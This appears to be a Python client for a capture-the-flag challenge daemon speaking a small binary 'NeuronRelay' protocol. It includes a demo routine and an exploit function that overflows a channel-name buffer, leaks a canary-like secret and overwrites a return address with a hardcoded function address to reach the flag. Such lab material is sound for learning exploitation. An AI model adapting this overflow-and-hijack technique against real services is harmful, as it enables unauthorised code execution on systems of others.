#!/usr/bin/env python3
"""
NeuronRelay protocol client / playground.

Frame format (little endian):

    request :  uint16 len | uint8 opcode | uint8 payload[len]
    response:  uint16 len | uint8 status | uint8 payload[len]

Hello world:

    python3 relay_client.py <host> <port>

Try it on your local copy first:

    python3 relay_client.py --local ./ai-relayd

(the daemon reads ./flag, or prints a fake one if it is missing)
"""

import socket
import struct
import sys

OP_OPEN = 0x11
OP_DATA = 0x22
OP_INFO = 0x33
OP_QUIT = 0x44

ST_OK = 0
ST_ERR = 1


class RouterClient:
    def __init__(self, sock):
        self.sock = sock

    @classmethod
    def tcp(cls, host, port):
        return cls(socket.create_connection((host, port)))

    @classmethod
    def stdio(cls, argv):
        return cls(_StdioProcess(argv))

    def _recvn(self, n):
        data = bytearray()
        while len(data) < n:
            chunk = self.sock.recv(n - len(data))
            if not chunk:
                raise EOFError("relay closed the connection")
            data.extend(chunk)
        return bytes(data)

    def send(self, opcode, payload=b""):
        frame = struct.pack("<HB", len(payload), opcode) + payload
        self.sock.sendall(frame)

    def recv(self):
        hdr = self._recvn(3)
        length, status = struct.unpack("<HB", hdr)
        return status, self._recvn(length) if length else b""

    def request(self, opcode, payload=b""):
        self.send(opcode, payload)
        return self.recv()

    def open_channel(self, name):
        return self.request(OP_OPEN, name)

    def send_data(self, data):
        return self.request(OP_DATA, data)

    def info(self):
        return self.request(OP_INFO)

    def quit(self):
        self.send(OP_QUIT)


class _StdioProcess:
    """Minimal socket-like wrapper around a child process' stdin/stdout."""

    def __init__(self, argv):
        import subprocess
        self.proc = subprocess.Popen(argv, stdin=subprocess.PIPE,
                                     stdout=subprocess.PIPE)
        self.sock = self
        self._out = self.proc.stdout
        self._in = self.proc.stdin

    def recv(self, n):
        return self._out.read(n)

    def sendall(self, data):
        self._in.write(data)
        self._in.flush()


def demo(client):
    # the channel name length also advertises the context window (in bytes)
    status, name = client.open_channel(b"demo-channel")
    print("open  :", status, name)

    status, info = client.info()
    print("info  :", status, info)

    status, _ = client.send_data(b"hello model!")
    print("data  :", status)

    status, info = client.info()
    print("info  :", status, info)

    client.quit()

# found with gdb
CHAN_NAME_LEN = 24  # sizeof(bot_meta.name)
SUPER_INTEL_ADDR = 0x0804945B   # fixed address of super_intelligence
MAGIC = 0x536a41c6  # value of g_magic

def exploit(client):
    channel_window_size = 1 #smallest possible allocation

    client.open_channel(b"A")

    name_overflow_size = channel_window_size + CHAN_NAME_LEN
    client.send_data(b"A" * name_overflow_size)

    _, leaked_struct = client.info()
    leaked_secret = leaked_struct[CHAN_NAME_LEN: CHAN_NAME_LEN + 4]
    leaked_secret = struct.unpack("<I", leaked_secret)[0]

    payload = struct.pack("<I", MAGIC)
    filler_size = name_overflow_size - len(payload)
    payload += b"A" * filler_size
    payload += struct.pack("<I", leaked_secret)
    payload += struct.pack("<I", SUPER_INTEL_ADDR)

    client.send(OP_DATA, payload)
    raw = client.sock.recv(4096)
    print(raw.decode(errors="replace"))



def main(argv):
    if len(argv) == 3 and argv[1] == "--local":
        client = RouterClient.stdio([argv[2]])
    elif len(argv) == 3:
        client = RouterClient.tcp(argv[1], int(argv[2]))
    elif len(argv) == 4 and argv[1] == "--exploit" and argv[2] == "--local":
        client = RouterClient.stdio([argv[3]])
        exploit(client)
        return 0
    elif len(argv) == 4 and argv[1] == "--exploit":
        client = RouterClient.tcp(argv[2], int(argv[3]))
        exploit(client)
        return 0
    else:
        print(__doc__)
        return 2
    demo(client)
    return 0


if __name__ == "__main__":
    sys.exit(main(sys.argv))
